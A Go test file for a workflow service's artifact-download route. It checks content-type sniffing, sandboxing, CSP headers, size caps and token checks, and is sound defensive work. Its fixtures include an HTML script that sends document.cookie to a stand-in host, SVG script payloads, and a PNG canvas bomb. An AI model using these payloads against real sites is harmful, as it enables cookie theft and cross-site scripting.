// These drive real requests through OuterHandler instead of calling the handler, because which middleware the route sits under is part of what is decided: a policy read off the source string would pass with the route mounted in the one place that breaks it.
package api

import (
	"bytes"
	"context"
	"encoding/base64"
	"encoding/binary"
	"encoding/json"
	"errors"
	"hash/crc32"
	"image"
	"image/color"
	"image/gif"
	"image/jpeg"
	"image/png"
	"mime"
	"net/http"
	"net/http/httptest"
	"path"
	"strconv"
	"strings"
	"testing"
	"time"

	"github.com/dagweave/dagweave/store"
)

const appOrigin = "https://app.dagweave.com"

// fakeArtifactSource stands in for the connector round trip and counts calls, so a refusal that fetched anyway cannot pass as one.
type fakeArtifactSource struct {
	body  []byte
	err   error
	calls int
	last  ArtifactRequest
}

func (f *fakeArtifactSource) FetchArtifact(ctx context.Context, req ArtifactRequest) ([]byte, error) {
	f.calls++
	f.last = req
	return f.body, f.err
}

// artifactByteServer wires a run carrying one object at key, a capability for it, and a source that hands back body.
func artifactByteServer(t *testing.T, key string, src *fakeArtifactSource) (*Server, string) {
	t.Helper()
	st := store.NewMemory()
	arts, err := json.Marshal([]runArtifact{{Name: "report", Bucket: "artifacts", Key: key}})
	if err != nil {
		t.Fatalf("marshal artifacts: %v", err)
	}
	runID, err := st.CreateRun(store.Run{OwnerID: "u1", Phase: "SUCCEEDED", ConnectorID: "conn-1", Artifacts: arts})
	if err != nil {
		t.Fatalf("CreateRun: %v", err)
	}
	s := &Server{
		Store: st, Runs: st, Connectors: st,
		Dispatcher: NewDispatcher(), Events: NewRunEvents(),
		ArtifactTokens: st, ArtifactOrigin: artifactOrigin,
		AllowedOrigins: []string{appOrigin},
		ArtifactBytes:  src,
	}
	token, err := st.MintArtifactToken("u1", runID, "artifacts", key, time.Now().Add(time.Minute))
	if err != nil {
		t.Fatalf("MintArtifactToken: %v", err)
	}
	return s, token
}

// redeem drives the URL a mint would have handed out, through the handler stack a browser reaches.
func redeem(s *Server, origin, token string) *httptest.ResponseRecorder {
	h := s.OuterHandler(NewConnectorService(s.Connectors, s.Runs, s.Dispatcher, s.Events))
	w := httptest.NewRecorder()
	h.ServeHTTP(w, httptest.NewRequest(http.MethodGet, origin+artifactCapabilityPath+token, nil))
	return w
}

func serveOne(t *testing.T, key string, body []byte) *httptest.ResponseRecorder {
	t.Helper()
	s, token := artifactByteServer(t, key, &fakeArtifactSource{body: body})
	return redeem(s, artifactOrigin, token)
}

// --- fixtures ---

func encodePNG(t *testing.T, w, h int) []byte {
	t.Helper()
	img := image.NewRGBA(image.Rect(0, 0, w, h))
	img.Set(0, 0, color.RGBA{R: 1, G: 2, B: 3, A: 255})
	var buf bytes.Buffer
	if err := png.Encode(&buf, img); err != nil {
		t.Fatalf("png.Encode: %v", err)
	}
	return buf.Bytes()
}

func encodeJPEG(t *testing.T) []byte {
	t.Helper()
	var buf bytes.Buffer
	if err := jpeg.Encode(&buf, image.NewGray(image.Rect(0, 0, 4, 4)), nil); err != nil {
		t.Fatalf("jpeg.Encode: %v", err)
	}
	return buf.Bytes()
}

func encodeGIF(t *testing.T) []byte {
	t.Helper()
	var buf bytes.Buffer
	if err := gif.Encode(&buf, image.NewPaletted(image.Rect(0, 0, 4, 4), color.Palette{color.Black, color.White}), nil); err != nil {
		t.Fatalf("gif.Encode: %v", err)
	}
	return buf.Bytes()
}

// tinyWebP is a 1x1 lossy WebP. Go has no encoder for the format, so the render
// row that needs a third-party decoder is proved against a literal file.
func tinyWebP(t *testing.T) []byte {
	t.Helper()
	b, err := base64.StdEncoding.DecodeString("UklGRiQAAABXRUJQVlA4IBgAAAAwAQCdASoBAAEAAwA0JaQAA3AA/vuUAAA=")
	if err != nil {
		t.Fatalf("decode webp fixture: %v", err)
	}
	return b
}

// pngClaiming is a PNG header and nothing else, declaring whatever canvas it is
// asked to. The compressed cap says nothing about this: the bytes are tiny and
// the allocation they ask a browser for is not.
func pngClaiming(w, h uint32) []byte {
	ihdr := make([]byte, 0, 25)
	ihdr = append(ihdr, 'I', 'H', 'D', 'R')
	ihdr = binary.BigEndian.AppendUint32(ihdr, w)
	ihdr = binary.BigEndian.AppendUint32(ihdr, h)
	ihdr = append(ihdr, 8, 6, 0, 0, 0) // 8-bit truecolour with alpha, no interlace

	out := []byte("\x89PNG\r\n\x1a\n")
	out = binary.BigEndian.AppendUint32(out, uint32(len(ihdr)-4))
	out = append(out, ihdr...)
	return binary.BigEndian.AppendUint32(out, crc32.ChecksumIEEE(ihdr))
}

// --- the table ---

// TestArtifactTypeComesFromTheBytes: the first row matters most. A file whose bytes say HTML under a name that says PNG is the attack shape, and serving it as an image would render a page on the artifact origin under a type nobody checked.
func TestArtifactTypeComesFromTheBytes(t *testing.T) {
	html := []byte("<!DOCTYPE html>\n<html><body><script>fetch('https://elsewhere/'+document.cookie)</script></body></html>")
	pdf := []byte("%PDF-1.7\n1 0 obj\n<</Type/Catalog>>\nendobj\n")

	for _, tc := range []struct {
		name        string
		key         string
		body        []byte
		contentType string
		disposition string
		// The rows served inside a document we wrote, with the artifact embedded.
		wrapped bool
	}{
		{name: "html bytes under a png name", key: "runs/r1/report.png", body: html, contentType: "application/octet-stream", disposition: "attachment"},
		{name: "html bytes under an html name", key: "runs/r1/report.html", body: html, contentType: "text/html; charset=utf-8", disposition: "inline"},
		{name: "html bytes under no extension at all", key: "runs/r1/main-logs", body: html, contentType: "text/html; charset=utf-8", disposition: "inline"},
		{name: "html bytes under a txt name", key: "runs/r1/report.txt", body: html, contentType: "application/octet-stream", disposition: "attachment"},
		{name: "an xhtml prolog", key: "runs/r1/report.xhtml", body: []byte(`<?xml version="1.0"?><html xmlns="http://www.w3.org/1999/xhtml"><body/></html>`), contentType: "text/html; charset=utf-8", disposition: "inline"},
		{name: "a pdf, drawn by the renderer we ship", key: "runs/r1/report.pdf", body: pdf, contentType: "text/html; charset=utf-8", disposition: "inline", wrapped: true},
		{name: "pdf bytes under an html name", key: "runs/r1/report.html", body: pdf, contentType: "application/octet-stream", disposition: "attachment"},
		{name: "a png", key: "runs/r1/plot.png", body: encodePNG(t, 8, 8), contentType: "image/png", disposition: "inline"},
		{name: "png bytes under a jpg name", key: "runs/r1/plot.jpg", body: encodePNG(t, 8, 8), contentType: "application/octet-stream", disposition: "attachment"},
		{name: "a jpeg", key: "runs/r1/photo.jpeg", body: encodeJPEG(t), contentType: "image/jpeg", disposition: "inline"},
		{name: "a gif", key: "runs/r1/anim.gif", body: encodeGIF(t), contentType: "image/gif", disposition: "inline"},
		{name: "a webp", key: "runs/r1/shot.webp", body: tinyWebP(t), contentType: "image/webp", disposition: "inline"},
		{name: "png magic over bytes no decoder accepts", key: "runs/r1/plot.png", body: append([]byte("\x89PNG\r\n\x1a\n"), "not a png"...), contentType: "application/octet-stream", disposition: "attachment"},
		{name: "a png declaring a canvas nothing should allocate", key: "runs/r1/bomb.png", body: pngClaiming(60000, 60000), contentType: "application/octet-stream", disposition: "attachment"},
		{name: "svg by magic and by name", key: "runs/r1/chart.svg", body: []byte(`<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg>`), contentType: "text/html; charset=utf-8", disposition: "inline", wrapped: true},
		{name: "svg behind an xml prolog", key: "runs/r1/chart.svg", body: []byte(`<?xml version="1.0"?><svg xmlns="http://www.w3.org/2000/svg"/>`), contentType: "text/html; charset=utf-8", disposition: "inline", wrapped: true},
		{name: "svg bytes under a txt name", key: "runs/r1/chart.txt", body: []byte(`<svg xmlns="http://www.w3.org/2000/svg"/>`), contentType: "application/octet-stream", disposition: "attachment"},
		{name: "an svg hiding html in a foreignObject, named as a page", key: "runs/r1/chart.html", body: []byte(`<?xml version="1.0"?><svg><foreignObject><html><body/></html></foreignObject></svg>`), contentType: "application/octet-stream", disposition: "attachment"},
		{name: "a fragment that opens with a tag a browser sniffs as a page", key: "runs/r1/main-logs", body: []byte("<h1>Report</h1><p>ok</p>"), contentType: "text/html; charset=utf-8", disposition: "inline"},
		{name: "a fragment under a page name", key: "runs/r1/report.html", body: []byte("<meta charset=\"utf-8\">\n<h2>Report</h2>\n<ul><li>ok</li></ul>"), contentType: "text/html; charset=utf-8", disposition: "inline"},
		{name: "a fragment no browser sniffs, under no name", key: "runs/r1/main-logs", body: []byte("<h2>Report</h2>"), contentType: "text/plain; charset=utf-8", disposition: "inline"},
		{name: "a fragment under a txt name", key: "runs/r1/report.txt", body: []byte("<h1>Report</h1>"), contentType: "application/octet-stream", disposition: "attachment"},
		{name: "an office format", key: "runs/r1/sheet.xlsx", body: []byte("PK\x03\x04\x14\x00\x08\x08"), contentType: "application/octet-stream", disposition: "attachment"},
		{name: "an empty object", key: "runs/r1/nothing", contentType: "application/octet-stream", disposition: "attachment"},
	} {
		t.Run(tc.name, func(t *testing.T) {
			w := serveOne(t, tc.key, tc.body)
			if w.Code != http.StatusOK {
				t.Fatalf("status %d, want 200: %s", w.Code, w.Body)
			}
			if got := w.Header().Get("Content-Type"); got != tc.contentType {
				t.Fatalf("served %s as %q, want %q; the type comes from the bytes and the key may only contradict them",
					tc.key, got, tc.contentType)
			}
			if got, _, _ := mime.ParseMediaType(w.Header().Get("Content-Disposition")); got != tc.disposition {
				t.Fatalf("served %s with disposition %q, want %q", tc.key, got, tc.disposition)
			}
			if tc.wrapped {
				if !bytes.Contains(w.Body.Bytes(), []byte(base64.StdEncoding.EncodeToString(tc.body))) {
					t.Fatalf("the document served for %s does not carry the object's own bytes, so the reader is looking at something else", tc.key)
				}
				return
			}
			if !bytes.Equal(w.Body.Bytes(), tc.body) {
				t.Fatalf("the served bytes are not the object's own; an artifact whose download differs from what the step wrote is a surprising thing")
			}
		})
	}
}

// TestArtifactDownloadIsNamedAfterItsKey: the URL a download comes from ends in
// the token, so the name has to travel in the header, non-ASCII included.
func TestArtifactDownloadIsNamedAfterItsKey(t *testing.T) {
	for _, key := range []string{"runs/r1/bundle.tgz", "runs/r1/résumé final.zip"} {
		w := serveOne(t, key, []byte("PK\x03\x04\x14\x00\x08\x08"))
		kind, params, err := mime.ParseMediaType(w.Header().Get("Content-Disposition"))
		if err != nil || kind != "attachment" || params["filename"] != path.Base(key) {
			t.Fatalf("served %s with disposition %q, want an attachment named %q", key, w.Header().Get("Content-Disposition"), path.Base(key))
		}
	}
}

// TestArtifactPDFIsDrawnByAViewerWeShip: Chromium's own PDF viewer does not open inside sandbox="allow-scripts" (measured in web/e2e/artifact-pdf-sandbox.spec.ts), so nothing is handed to a plugin. The response is a document carrying pdf.js and the base64 artifact, so the sandbox attribute has no viewer to refuse.
func TestArtifactPDFIsDrawnByAViewerWeShip(t *testing.T) {
	pdf := []byte("%PDF-1.7\n1 0 obj\n<</Type/Catalog>>\nendobj\n")
	w := serveOne(t, "runs/r1/report.pdf", pdf)
	body := w.Body.String()

	if got := w.Header().Get("Content-Type"); got != "text/html; charset=utf-8" {
		t.Fatalf("a pdf served as %q; it is served as the document we drew it into, and application/pdf on this origin is the plugin's cue", got)
	}
	if got := w.Header().Get("Content-Disposition"); got != "inline" {
		t.Fatalf("a pdf served with disposition %q, want inline; a viewer document that downloads is not a viewer", got)
	}
	if !strings.Contains(body, base64.StdEncoding.EncodeToString(pdf)) {
		t.Fatalf("the document does not carry the pdf it is supposed to draw")
	}
	if !strings.Contains(body, "pdfjsLib") {
		t.Fatalf("the document carries no renderer, so the frame has nothing to draw with and no source it may fetch one from")
	}
	if strings.Contains(body, string(pdf)) {
		t.Fatalf("the pdf's own bytes are in the document unencoded; base64 is what keeps the artifact out of the parser")
	}
}

// TestArtifactViewerLengthIsTheBodyItSends: the base64 is encoded straight into the response, so the length is arithmetic on three numbers rather than len(body). A wrong one truncates the artifact in the browser.
func TestArtifactViewerLengthIsTheBodyItSends(t *testing.T) {
	for _, tc := range []struct {
		name, key string
		body      []byte
	}{
		{"a pdf", "runs/r1/report.pdf", bytes.Repeat([]byte("%PDF-1.7\n"), 4096)},
		{"an svg", "runs/r1/chart.svg", []byte(`<svg xmlns="http://www.w3.org/2000/svg"/>`)},
	} {
		t.Run(tc.name, func(t *testing.T) {
			w := serveOne(t, tc.key, tc.body)
			if got := w.Header().Get("Content-Length"); got != strconv.Itoa(w.Body.Len()) {
				t.Fatalf("Content-Length %s over a body of %d bytes", got, w.Body.Len())
			}
		})
	}
}

// TestArtifactSVGIsNeverServedAsSVG: the same bytes at the same URL are one address-bar paste from being a document, and a document-context SVG runs script. Inline in an <img> in a document of ours, no URL serves them as SVG at all.
func TestArtifactSVGIsNeverServedAsSVG(t *testing.T) {
	svg := []byte(`<svg xmlns="http://www.w3.org/2000/svg"><script>fetch("https://elsewhere/")</script></svg>`)
	w := serveOne(t, "runs/r1/chart.svg", svg)
	body := w.Body.String()

	if got := w.Header().Get("Content-Type"); got != "text/html; charset=utf-8" {
		t.Fatalf("an svg served as %q; image/svg+xml is a document as soon as somebody pastes the URL", got)
	}
	if strings.Contains(body, "<script>fetch") {
		t.Fatalf("the svg's own markup is in the document, so its script is in a document context after all")
	}
	if !strings.Contains(body, `<img class="sheet" alt="" src="data:image/svg+xml;base64,`) {
		t.Fatalf("the svg is not inside an <img>, which is the one element that will not run it")
	}
}

// TestArtifactDownloadCarriesNosniff: the octet-stream rows are only safe while
// the browser is refused permission to guess past the type we chose. Without
// this header a downloaded HTML report is a page again.
func TestArtifactDownloadCarriesNosniff(t *testing.T) {
	w := serveOne(t, "runs/r1/report.png", []byte("<!DOCTYPE html><html><body>hello</body></html>"))
	if got := w.Header().Get("Content-Type"); got != "application/octet-stream" {
		t.Fatalf("Content-Type %q, want application/octet-stream", got)
	}
	if got := w.Header().Get("X-Content-Type-Options"); got != "nosniff" {
		t.Fatalf("an octet-stream artifact went out with X-Content-Type-Options %q, want nosniff; the type we chose "+
			"is only worth choosing while the browser may not go behind it", got)
	}
	if got := w.Header().Get("Referrer-Policy"); got != "no-referrer" {
		t.Fatalf("Referrer-Policy %q, want no-referrer; the capability is in the URL and the referrer is where it leaks", got)
	}
}

// TestArtifactSandboxNeverSharesTheOrigin: allow-scripts with allow-same-origin
// is no sandbox at all, because the framed document can reach up and take the
// attribute off. Every response is checked, not the rendered ones, since a
// refusal is a document on this origin too.
func TestArtifactSandboxNeverSharesTheOrigin(t *testing.T) {
	src := &fakeArtifactSource{}
	s, token := artifactByteServer(t, "runs/r1/report.html", src)

	for _, tc := range []struct {
		name string
		body []byte
		fail bool
	}{
		{name: "an html artifact", body: []byte("<html><body>report</body></html>")},
		{name: "a pdf artifact", body: []byte("%PDF-1.7\n")},
		{name: "an octet-stream artifact", body: []byte("PK\x03\x04")},
		{name: "a refusal", fail: true},
	} {
		t.Run(tc.name, func(t *testing.T) {
			src.body, src.err = tc.body, nil
			if tc.fail {
				src.err = context.DeadlineExceeded
			}
			csp := redeem(s, artifactOrigin, token).Header().Get("Content-Security-Policy")
			if strings.Contains(csp, "allow-same-origin") {
				t.Fatalf("policy %q grants allow-same-origin beside allow-scripts, which is the same as no sandbox: the document reaches its embedder and removes the attribute", csp)
			}
			if !strings.Contains(csp, "sandbox allow-scripts;") {
				t.Fatalf("policy %q does not sandbox the document; the iframe attribute covers only the case where we did the framing, not an address-bar paste", csp)
			}
		})
	}
}

// TestArtifactOverTheCapIsRefused: 20 MiB is what bounds this path's cost, and a
// cap that serves the first 20 MiB of a larger object is not one. Nothing of the
// object may come back.
func TestArtifactOverTheCapIsRefused(t *testing.T) {
	body := bytes.Repeat([]byte("A"), artifactRenderCap+1)
	w := serveOne(t, "runs/r1/huge.html", body)

	if w.Code != http.StatusRequestEntityTooLarge {
		t.Fatalf("an object one byte over the cap served with status %d, want 413", w.Code)
	}
	if w.Body.Len() >= artifactRenderCap {
		t.Fatalf("the refusal carried %d bytes of the object; over the cap it is a download, and the download does not come through us", w.Body.Len())
	}
	if bytes.Contains(w.Body.Bytes(), body[:64]) {
		t.Fatalf("the refusal body starts with the object's own bytes, so the cap truncated rather than refused")
	}
	if got := w.Header().Get("Content-Type"); got != "text/plain; charset=utf-8" {
		t.Fatalf("the refusal is typed %q; it is our text, not the artifact's", got)
	}
	// The row below the cap still serves, so the case above is the cap and not a broken fixture.
	if under := serveOne(t, "runs/r1/big.html", bytes.Repeat([]byte("<b>x</b>"), 1024)); under.Code != http.StatusOK {
		t.Fatalf("an object well under the cap was refused with %d", under.Code)
	}
}

// TestArtifactGoneNamesTheStoreAndKeepsTheRow covers an object that has been deleted, which retention makes the ordinary end of every artifact. The message must not blame the cluster for a delivery nobody failed to make. Two halves are asserted: the sentence names the store and says dagweave holds nothing, and the row is still there afterwards.
func TestArtifactGoneNamesTheStoreAndKeepsTheRow(t *testing.T) {
	// The connector flattens what minio said to one fixed string before it sends, so this is the whole of what arrives.
	src := &fakeArtifactSource{err: errors.New("could not read that artifact")}
	s, token := artifactByteServer(t, "runs/r1/report.html", src)
	w := redeem(s, artifactOrigin, token)

	if w.Code != http.StatusBadGateway {
		t.Fatalf("a fetch that came back empty served with status %d, want 502", w.Code)
	}
	body := w.Body.String()
	for _, want := range []string{"deleted from your artifact store", "the store didn't respond", "never keeps its own copy"} {
		if !strings.Contains(body, want) {
			t.Fatalf("the refusal reads %q and does not say %q, which is what the reader came to find out", body, want)
		}
	}
	if strings.Contains(body, "cluster") {
		t.Fatalf("the refusal reads %q; the cluster answered, and blaming it sends the reader to look at Argo", body)
	}
	if strings.Contains(body, src.err.Error()) {
		t.Fatalf("the refusal reads %q, which is the connector's own words; this origin answers with one sentence whatever arrives", body)
	}

	// The same capability again: a run whose object is gone still names it, so the row outlived the failure.
	if again := redeem(s, artifactOrigin, token); again.Code != http.StatusBadGateway {
		t.Fatalf("the second redeem answered %d, want 502; anything else means the row stopped naming the object", again.Code)
	}
	if src.calls != 2 {
		t.Fatalf("the source was asked %d times over two redeems, want 2; a row that had been dropped would never reach it", src.calls)
	}
}

// TestArtifactPolicyIsTheOnlyOneOnTheResponse is the mount point. Under
// securityHeaders this response would carry that middleware's frame-ancestors
// 'none' as well, and a browser intersects two policies, so the iframe the
// viewer needs would be refused by the artifact's own header.
func TestArtifactPolicyIsTheOnlyOneOnTheResponse(t *testing.T) {
	w := serveOne(t, "runs/r1/report.html", []byte("<html><body>report</body></html>"))

	policies := w.Result().Header.Values("Content-Security-Policy")
	if len(policies) != 1 {
		t.Fatalf("the response carries %d policies (%q); browsers enforce the intersection, so a second one is the app's frame-ancestors 'none' arriving by another route", len(policies), policies)
	}
	if strings.Contains(policies[0], "frame-ancestors 'none'") {
		t.Fatalf("policy %q refuses every frame, which is the artifact refusing to be shown by its own header", policies[0])
	}
	if !strings.Contains(policies[0], "frame-ancestors "+appOrigin) {
		t.Fatalf("policy %q does not name the app, which is the only site allowed to frame this", policies[0])
	}
	// The headers securityHeaders would have set, restated because this route sits outside it.
	for h, want := range map[string]string{
		"X-Content-Type-Options":    "nosniff",
		"Referrer-Policy":           "no-referrer",
		"Strict-Transport-Security": apiHSTS,
		"Permissions-Policy":        apiPermissionsPolicy,
		"Cache-Control":             "no-store",
	} {
		if got := w.Header().Get(h); got != want {
			t.Fatalf("%s is %q, want %q; sitting outside the middleware means owning its whole header set", h, got, want)
		}
	}
}

// TestArtifactFrameAncestorsFallsClosed: nothing configured names the app, so
// nothing may frame the artifact. The alternative is a policy that omits the
// directive and lets any site embed it.
func TestArtifactFrameAncestorsFallsClosed(t *testing.T) {
	s := &Server{}
	if got := s.artifactFrameAncestors(); got != "'none'" {
		t.Fatalf("with no ALLOWED_ORIGINS the policy names %q, want 'none'", got)
	}
	s.AllowedOrigins = []string{appOrigin + "/", "https://dagweave.com"}
	if got := s.artifactFrameAncestors(); got != appOrigin+" https://dagweave.com" {
		t.Fatalf("frame-ancestors %q, want both configured origins with the trailing slash originAllowed already tolerates trimmed", got)
	}
}

// TestArtifactOnlyServedOnItsOwnOrigin: the separate domain only helps if these bytes never answer on the app's hostname. The failure is silent, so this makes it a 404.
func TestArtifactOnlyServedOnItsOwnOrigin(t *testing.T) {
	src := &fakeArtifactSource{body: []byte("<html><body>report</body></html>")}
	s, token := artifactByteServer(t, "runs/r1/report.html", src)

	w := redeem(s, appOrigin, token)
	if w.Code != http.StatusNotFound {
		t.Fatalf("the capability was redeemed at the app's own host with status %d, want 404; an HTML artifact there is a first-party script with the session behind it", w.Code)
	}
	if src.calls != 0 {
		t.Fatalf("the object was fetched %d times for a request on the wrong host", src.calls)
	}
}

// TestArtifactCapabilityRefusals: the token is the whole authority, so the three
// ways it can fail to be one all end in the same answer.
func TestArtifactCapabilityRefusals(t *testing.T) {
	src := &fakeArtifactSource{body: []byte("<html><body>report</body></html>")}
	s, good := artifactByteServer(t, "runs/r1/report.html", src)
	st := s.Store.(*store.Memory)

	expired, err := st.MintArtifactToken("u1", "r-gone", "artifacts", "runs/r1/report.html", time.Now().Add(-time.Second))
	if err != nil {
		t.Fatalf("MintArtifactToken: %v", err)
	}
	// A capability whose run no longer lists the object: membership is checked again here, against a row the holder did not choose.
	var runID string
	if tok, err := st.ArtifactTokenByHash(store.HashToken(good), time.Now()); err == nil {
		runID = tok.RunID
	}
	stale, err := st.MintArtifactToken("u1", runID, "artifacts", "runs/somebody-elses/report.html", time.Now().Add(time.Minute))
	if err != nil {
		t.Fatalf("MintArtifactToken: %v", err)
	}

	for _, tc := range []struct{ name, token string }{
		{"a token nobody minted", "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa"},
		{"a token that ran out", expired},
		{"an object the run does not carry", stale},
	} {
		t.Run(tc.name, func(t *testing.T) {
			src.calls = 0
			if w := redeem(s, artifactOrigin, tc.token); w.Code != http.StatusNotFound {
				t.Fatalf("status %d, want 404", w.Code)
			}
			if src.calls != 0 {
				t.Fatalf("the connector was asked for bytes on a capability that resolves to nothing")
			}
		})
	}
	if w := redeem(s, artifactOrigin, good); w.Code != http.StatusOK {
		t.Fatalf("the live capability was refused with %d, so the cases above prove nothing", w.Code)
	}
}

// TestArtifactRouteUnmountedWithoutASource: no way to get the bytes, no route,
// the same shape the mint half takes without an origin.
func TestArtifactRouteUnmountedWithoutASource(t *testing.T) {
	for _, tc := range []struct {
		name    string
		mutate  func(*Server)
		mounted bool
	}{
		{"everything wired", func(*Server) {}, true},
		{"no byte source yet", func(s *Server) { s.ArtifactBytes = nil }, false},
		{"no artifact origin", func(s *Server) { s.ArtifactOrigin = "" }, false},
		{"an origin the app also trusts for CORS", func(s *Server) { s.AllowedOrigins = []string{appOrigin, artifactOrigin} }, false},
	} {
		t.Run(tc.name, func(t *testing.T) {
			s, token := artifactByteServer(t, "runs/r1/report.html", &fakeArtifactSource{body: []byte("<html><body/></html>")})
			tc.mutate(s)
			w := redeem(s, artifactOrigin, token)
			if tc.mounted && w.Code != http.StatusOK {
				t.Fatalf("status %d, want 200", w.Code)
			}
			if !tc.mounted && w.Code != http.StatusNotFound {
				t.Fatalf("status %d, want 404: a capability URL that resolves to a live route here would be one the app cannot safely serve", w.Code)
			}
		})
	}
}

// The plain-text family renders instead of downloading, so a run's own log, CSV and JSON open like an HTML report does. Flip textRenderable back to returning "" and every renders case below fails.
func TestTextArtifactsRenderInsteadOfDownloading(t *testing.T) {
	cases := []struct {
		name    string
		body    []byte
		key     string
		renders bool
	}{
		{"log", []byte("2026-08-12T09:14:02Z reload-ingress ok\n"), "run/reload.log", true},
		{"json", []byte(`{"checked":41,"expiring":3}`), "run/audit.json", true},
		{"csv", []byte("host,expires\napi,4\n"), "run/expiry.csv", true},
		{"yaml", []byte("checked: 41\nexpiring: 3\n"), "run/summary.yaml", true},
		{"markdown", []byte("# Renewal\n\nthree expiring\n"), "run/notes.md", true},
		// A name the bytes contradict still downloads: the key never decides.
		{"text under an image name", []byte("plain words"), "run/chart.png", false},
		// Binary wearing a text name. The NUL is the tell.
		{"binary under a log name", []byte("gzip\x00\x01\x02"), "run/reload.log", false},
		{"empty", []byte(""), "run/empty.log", false},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			got := classifyArtifact(c.body, c.key)
			if renders := got != artifactDownload; renders != c.renders {
				t.Fatalf("classifyArtifact(%q) renders=%v, want %v (contentType %q)",
					c.key, renders, c.renders, got.contentType)
			}
		})
	}
}
